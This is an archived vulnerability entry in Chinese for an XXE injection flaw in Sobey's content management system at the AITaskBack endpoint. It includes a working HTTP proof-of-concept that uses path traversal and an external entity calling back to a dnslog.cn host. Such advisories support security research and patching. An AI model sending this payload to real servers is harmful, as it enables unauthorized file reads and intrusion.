---
title: 索贝内容管理系统 AITaskBack xml注入
cve: ''
severity: 高危
type: XML注入
vendor: 索贝
product: 索贝内容管理系统
published: '2025-08-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9941.html
biupoc_url: https://poc.biu.life/ti/OqWhuwlgC8457ZQ5Ajwxfd6pkvfBqI0goZkDwyYO8D_9z5W4cw5ajqrU65a4WoP5HjwkO-AEqlLKO2SK1r4FEZZq_sb-tXrr
references:
- https://mrxn.net/jswz/sobey-AIInt-AITaskBack-xxe.html
- https://ddpoc.com/DVB-2025-9941.html
- https://mrxn.net/jswz/page/14
- https://www.gm7.org/archives/32778
- https://mrxn.net/record/202508
- https://zhousa.com/archives/90731.html
---

# 索贝内容管理系统 AITaskBack xml注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OqWhuwlgC8457ZQ5Ajwxfd6pkvfBqI0goZkDwyYO8D_9z5W4cw5ajqrU65a4WoP5HjwkO-AEqlLKO2SK1r4FEZZq_sb-tXrr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML注入
- **影响产品**：索贝内容管理系统
- **收录日期**：2025-08-19
- **PoC 状态**：Public

## 描述

索贝 /sobey-mchEditor/mch/AIInt/AITaskBack接口存在XML外部实体注入（XXE）漏洞。攻击者可以通过构造恶意的XML数据包，利用该漏洞读取服务器上的敏感文件或发起其他恶意操作，可能导致敏感信息泄露。

## PoC

```http
POST /sobey-mchEditor/js/%2e%2e/mch/AIInt/AITaskBack?contentid=1&token=&siteCode= HTTP/1.1
Host: 
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "http://xxe.2qa24o.dnslog.cn/xxe_test">
]>
<root>
  <TextResult>&xxe;</TextResult>
</root>
```

独立文件：[`pocs/2025/2025_索贝内容管理系统-aitaskback-xml注入.http`](../../pocs/2025/2025_索贝内容管理系统-aitaskback-xml注入.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9941.html
- https://mrxn.net/jswz/sobey-AIInt-AITaskBack-xxe.html
- https://ddpoc.com/DVB-2025-9941.html
- https://mrxn.net/jswz/page/14
- https://www.gm7.org/archives/32778
- https://mrxn.net/record/202508
- https://zhousa.com/archives/90731.html
